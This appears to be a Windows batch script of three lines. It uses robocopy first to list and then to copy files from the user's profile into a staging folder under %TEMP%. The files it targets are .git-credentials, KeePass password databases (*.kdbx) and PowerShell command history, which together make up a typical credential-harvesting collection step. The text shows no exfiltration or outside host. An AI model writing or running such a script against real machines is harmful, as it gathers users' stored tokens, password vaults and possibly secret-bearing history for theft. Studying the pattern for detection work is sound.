@echo off
robocopy "%USERPROFILE%" "%TEMP%\inventory" .git-credentials *.kdbx ConsoleHost_history.txt /L /S
robocopy "%USERPROFILE%" "%TEMP%\stage" .git-credentials *.kdbx ConsoleHost_history.txt /S
